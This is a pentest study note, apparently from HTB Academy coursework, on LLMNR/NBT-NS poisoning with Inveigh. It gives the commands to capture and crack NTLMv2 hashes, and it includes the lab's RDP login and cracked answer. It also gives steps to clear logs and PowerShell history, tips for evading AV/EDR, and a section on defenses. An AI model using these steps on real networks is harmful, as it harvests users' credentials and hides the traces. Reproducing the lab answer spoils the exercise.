# LLMNR/NBT-NS Poisoning (Inveigh) — Windows Credential Harvesting
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR]
> **WHEN:** You have compromised a Windows host or are operating from a Windows attack box within the target network, and need to capture NTLMv2 hashes via name resolution spoofing.
>
> **FLOW:** PREPARE ENVIRONMENT → START INVEIGH (PS/C#) → CAPTURE TRAFFIC → EXTRACT HASHES → CRACK OFFLINE → PIVOT
>
> **PRIMARY CHECKS:** `Invoke-Inveigh` / `Inveigh.exe` → UDP 5355 (LLMNR) / UDP 137 (NBNS) → `hashcat -m 5600`
>
> **GOAL:** Poison local network name resolution requests to intercept and capture NTLMv2 challenge/response hashes from legitimate users, enabling offline cracking and lateral movement.

---

## 🎯 OBJECTIVE

Execute LLMNR (Link-Local Multicast Name Resolution) and NBT-NS (NetBIOS Name Service) poisoning attacks natively from a Windows environment using **Inveigh**. This technique mimics the functionality of Linux-based tools like Responder but leverages Windows-native execution, blending in with the environment while providing real-time interactive console management and comprehensive multi-protocol spoofing capabilities.

---

# 🔎 01 — DISCOVERY & PREPARATION

## Tool Locations
- **PowerShell Version:** `C:\Tools\Inveigh.ps1` (Original, legacy, but highly functional)
- **C# Version (InveighZero):** `C:\Tools\Inveigh.exe` (Actively maintained, standalone executable)

## Pre-Execution Checks
```powershell
# Verify elevated privileges (Required for packet sniffing/spoofing)
whoami /priv | findstr SeDebugPrivilege

# Check for port conflicts (HTTP/HTTPS/SMB/LDAP)
netstat -ano | findstr ":80 :443 :445 :389"

# View all available Inveigh parameters (PowerShell)
Import-Module .\Inveigh.ps1
(Get-Command Invoke-Inveigh).Parameters
```

> [!CHECK]  
> **Key Protocol Targets:**
> - **LLMNR:** UDP 5355 (IPv4/IPv6 multicast name resolution)
> - **NBT-NS:** UDP 137 (NetBIOS name resolution)
> - **mDNS:** UDP 5353 (Optional, often disabled in enterprise)
> - **Capture Services:** SMB (445), HTTP (80), HTTPS (443), LDAP (389), WebDAV

---

# 🧭 02 — DECISION TREE

```text
                     WINDOWS ATTACK HOST COMPROMISED/READY
                          │
                          ▼
                 Do you have Local Admin / SYSTEM?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Use C# Inveigh   Use PowerShell 
              (Inveigh.exe)    Inveigh.ps1
                    │                 │
                    └────────┬────────┘
                             ▼
                 Start Inveigh with File & Console Output
                             │
                             ▼
                 Wait for LLMNR/NBT-NS requests 
                 from misconfigured clients
                             │
                             ▼
                 Press ESC → Interactive Console
                 GET NTLMV2UNIQUE / GET CLEARTEXT
                             │
                             ▼
                 Extract Hash → Transfer to Linux → Hashcat (Mode 5600)
                             │
                             ▼
                 Lateral Movement (Pass-the-Hash / Crack)
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — PowerShell Inveigh (Legacy/Stable)

> [!WHEN]  
> You need a script-based approach that can be easily modified, obfuscated, or executed via constrained language mode bypasses.

### EXECUTE
```powershell
# Import the module
Import-Module .\Inveigh.ps1

# Start Inveigh with LLMNR, NBNS, Console, and File output enabled
Invoke-Inveigh Y -NBNS Y -ConsoleOutput Y -FileOutput Y
```

### EXPECTED OUTPUT
```text
[*] Inveigh 1.506 started at 2022-02-28T19:26:30
[+] Elevated Privilege Mode = Enabled
[+] Primary IP Address = 172.16.5.25
[+] Spoofer IP Address = 172.16.5.25
[+] LLMNR Spoofer = Enabled
[+] NBNS Spoofer For Types 00,20 = Enabled
[+] SMB Capture = Enabled
[+] HTTP Capture = Enabled
[+] HTTPS Capture = Enabled
[+] File Output = Enabled
[+] Output Directory = C:\Tools
WARNING: [!] Run Stop-Inveigh to stop
[*] Press any key to stop console output
```

---

## Attack Vector 2 — C# Inveigh (InveighZero)

> [!WHEN]  
> You want the actively maintained version with better performance, standalone execution (no PowerShell dependency), and advanced packet sniffing capabilities.

### EXECUTE
```cmd
# Run C# version with default aggressive settings
.\Inveigh.exe
```

### EXPECTED OUTPUT
```text
[*] Inveigh 2.0.4 [Started 2022-02-28T20:03:28 | PID 6276]
[+] Packet Sniffer Addresses [IP 172.16.5.25 | IPv6 fe80::...]
[+] Listener Addresses [IP 0.0.0.0 | IPv6 ::]
[+] Spoofer Reply Addresses [IP 172.16.5.25 | IPv6 fe80::...]
[+] Spoofer Options [Repeat Enabled | Local Attacks Disabled]
[+] DNS Packet Sniffer [Type A]
[+] LLMNR Packet Sniffer [Type A]
[+] HTTP Listener [HTTPAuth NTLM | WPADAuth NTLM | Port 80]
[+] WebDAV [WebDAVAuth NTLM]
[+] LDAP Listener [Port 389]
[+] SMB Packet Sniffer [Port 445]
[+] File Output [C:\Tools]
[*] Press ESC to enter/exit interactive console
```
> [!CHECK]  
> **Legend:** `[+]` = Enabled by default, `[ ]` = Disabled by default.

---

## Attack Vector 3 — Interactive Console & Hash Extraction

> [!WHEN]  
> Inveigh is running, and you need to view, filter, or manage captured credentials in real-time without stopping the tool.

### EXECUTE
1. Press **ESC** to enter the interactive console.
2. Use the following commands to query captured data:

```text
GET NTLMV2UNIQUE      # Get one captured NTLMv2 hash per user (Best for cracking)
GET NTLMV2USERNAMES   # Get usernames and source IPs/hostnames for captured hashes
GET CLEARTEXTUNIQUE   # Get unique captured cleartext credentials (HTTP Basic Auth, etc.)
GET LOG               # Get log entries; add search string to filter results
RESUME                # Resume real-time console output
STOP                  # Stop Inveigh gracefully
```

### EXAMPLE HASH OUTPUT (`GET NTLMV2UNIQUE`)
```text
backupagent::INLANEFREIGHT:B5013246091943D7:16A41B703C8D4F8F6AF75C47C3B50CB5:010100000000...
forend::INLANEFREIGHT:32FD89BD78804B04:DFEB0C724F3ECE90E42BAF061B78BFE2:010100000000...
```

---

# 🧪 04 — VERIFICATION (HTB Academy Lab Context)

### Lab Question
*"Run Inveigh and capture the NTLMv2 hash for the `svc_qualys` account. Crack and submit the cleartext password as the answer."*

### STEP-BY-STEP SOLUTION

#### 1. Connect & Start Inveigh
```powershell
# RDP to Windows attack box
xfreerdp /v:TARGET_IP /u:htb-student /p:Academy_student_AD!

# Navigate and Import
cd C:\Tools
Import-Module .\Inveigh.ps1

# Start with full logging
Invoke-Inveigh Y -NBNS Y -ConsoleOutput Y -FileOutput Y
```

#### 2. Wait for Capture (5+ minutes)
Watch the console or the generated `Inveigh-NTLMv2.txt` file for the target user:
```text
[+] [2022-06-17T23:13:10] SMB(445) NTLMv2 captured for INLANEFREIGHT\svc_qualys from 172.16.5.130(ACADEMY-EA-FILE):50370:
svc_qualys::INLANEFREIGHT:F9CAC827FD6ABFBF:4CF1F3B24BF1BF34D3ECC049D9FC7052:010100000000000086E60D7CDA82D801...
```

#### 3. Extract & Transfer Hash
```powershell
# Search and copy to clipboard
type .\Inveigh-NTLMv2.txt | Select-String -Pattern "svc_qualys" | Clip
```
*Transfer the copied hash to your Linux attack machine (e.g., via `echo` or a temporary web server).*

#### 4. Clean & Crack on Linux
```bash
# Save hash to file
echo "svc_qualys::INLANEFREIGHT:F9CAC827FD6ABFBF:4CF1F3B24BF1BF34D3ECC049D9FC7052:010100000000000086E60D7CDA82D801DFB87B40C430171C0000000002001A0049004E004C0041004E004500460052004500490047004800540001001E00410043004100440045004D0059002D00450041002D004D005300300031000400260049004E004C0041004E00450046005200450049004700480054002E004C004F00430041004C0003004600410043004100440045004D0059002D00450041002D004D005300300031002E0049004E004C0041004E00450046005200450049004700480054002E004C004F00430041004C000500260049004E004C0041004E00450046005200450049004700480054002E004C004F00430041004C000700080086E60D7CDA82D801060004000200000008003000300000000000000000000000003000006C04F59E654683B7ABEECE956F72B3A9164B0BD891DE9D612B30FF3E26D79F510A001000000000000000000000000000000000000900200063006900660073002F003100370032002E00310036002E0035002E00320035000000000000000000" > svc_qualys_hash.txt

# Remove newline characters (critical for Hashcat)
perl -p -i -e 's/\R//g;' svc_qualys_hash.txt

# Crack NTLMv2 hash (Mode 5600)
hashcat -m 5600 -w 3 -O svc_qualys_hash.txt /usr/share/wordlists/rockyou.txt
```

> [!SUCCESS]  
> **Lab Answer:** `security#1`

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Inveigh leaves log files and may trigger AV/EDR alerts if the C# version is flagged. Clean up artifacts post-engagement.

### Cleanup Procedures
```powershell
# 1. Stop Inveigh gracefully
Stop-Inveigh   # For PowerShell
# OR press 'q' / close the terminal for C#

# 2. Delete generated log files
Remove-Item C:\Tools\Inveigh-*.txt -Force
Remove-Item C:\Tools\Inveigh-Log.txt -Force

# 3. Clear PowerShell history
Remove-Item (Get-PSReadlineOption).HistorySavePath -ErrorAction SilentlyContinue
Clear-History
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
INVEIGH POISONING WORKFLOW
│
├── 1. PREPARE
│    └── Verify Admin rights → Check port conflicts (80, 445, 389)
│
├── 2. EXECUTE
│    ├── PowerShell: Invoke-Inveigh Y -NBNS Y -ConsoleOutput Y -FileOutput Y
│    └── C#: .\Inveigh.exe
│
├── 3. CAPTURE
│    └── Wait for traffic → Press ESC → GET NTLMV2UNIQUE
│
├── 4. EXTRACT & CRACK
│    ├── Copy hash → Transfer to Linux
│    ├── perl -p -i -e 's/\R//g;' hash.txt (Remove newlines)
│    └── hashcat -m 5600 hash.txt rockyou.txt
│
└── 5. CLEANUP
     └── Stop-Inveigh → Delete .txt logs → Clear history
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Syntax |
|---|---|
| **Start PS Inveigh** | `Invoke-Inveigh Y -NBNS Y -ConsoleOutput Y -FileOutput Y` |
| **Start C# Inveigh** | `.\Inveigh.exe` |
| **View Unique Hashes** | Press `ESC` → `GET NTLMV2UNIQUE` |
| **View Usernames** | Press `ESC` → `GET NTLMV2USERNAMES` |
| **Stop PS Inveigh** | `Stop-Inveigh` |
| **Extract Specific User** | `type .\Inveigh-NTLMv2.txt \| Select-String -Pattern "username"` |
| **Clean Hash for Hashcat** | `perl -p -i -e 's/\R//g;' hash.txt` |
| **Hashcat NTLMv2** | `hashcat -m 5600 -w 3 -O hash.txt /usr/share/wordlists/rockyou.txt` |
| **Disable LLMNR (GPO)** | `Computer Config → Admin Templates → Network → DNS Client → Turn OFF Multicast Name Resolution` |
| **Disable NBT-NS (Reg)** | `Set-ItemProperty -Path "HKLM:SYSTEM\...\NetBT\Parameters\Interfaces\*" -Name NetbiosOptions -Value 2` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection Signature (Event IDs / IOCs) | Mitigation |
|---|---|---|
| **LLMNR/NBT-NS Poisoning** | Unusual spikes in UDP 5355 / UDP 137 traffic. Honeypot requests for non-existent hosts receiving responses. | **Disable LLMNR** via GPO. **Disable NetBIOS over TCP/IP** via registry/GPO. |
| **NTLM Relay** | Event ID 4624 (Type 3) with NTLM authentication from internal IPs to high-value targets. | **Enforce SMB Signing** globally. Migrate to Kerberos. Implement EPA (Extended Protection for Authentication). |
| **Inveigh Execution** | Sysmon Event ID 1 (Process Creation) for `Inveigh.exe` or PowerShell loading `Inveigh.ps1`. Event ID 7 (Image Loaded) for network sniffing DLLs. | Deploy EDR with behavioral network sniffing detection. Restrict execution of unsigned binaries in `C:\Tools`. |
| **Service Installation** | Event ID 4697 / 7045 (A service was installed in the system) if Inveigh is installed as a service. | Monitor for unauthorized service creation, especially by non-system accounts. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the protocols exist."**
> 
> The vulnerability is **the inherent lack of authentication in legacy Windows name resolution protocols (LLMNR/NBT-NS), which blindly trust any host on the local subnet to answer name queries, allowing attackers to intercept and harvest credential hashes.**

> [!TLDR]  
> **1. Start Inveigh (PS or C#) → 2. Wait for captures → 3. Extract unique NTLMv2 hashes → 4. Clean newlines → 5. Crack with Hashcat (Mode 5600) → 6. Clean up logs.**

> [!WARNING]  
> **Inveigh requires elevated privileges** (Local Admin or SYSTEM) to bind to low-level network sockets and spoof responses. The C# version is more likely to trigger AV/EDR alerts due to its packet sniffing behavior, so operational security (obfuscation, renaming, or using the PowerShell version) may be required in heavily monitored environments. Always remove newline characters from captured hashes before passing them to Hashcat, or the crack will fail silently.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

> [!NOTE] 🔗 Related
> [[🐈 09_Hashcat]] · [[🧂 13_Pass_The_Hash]]
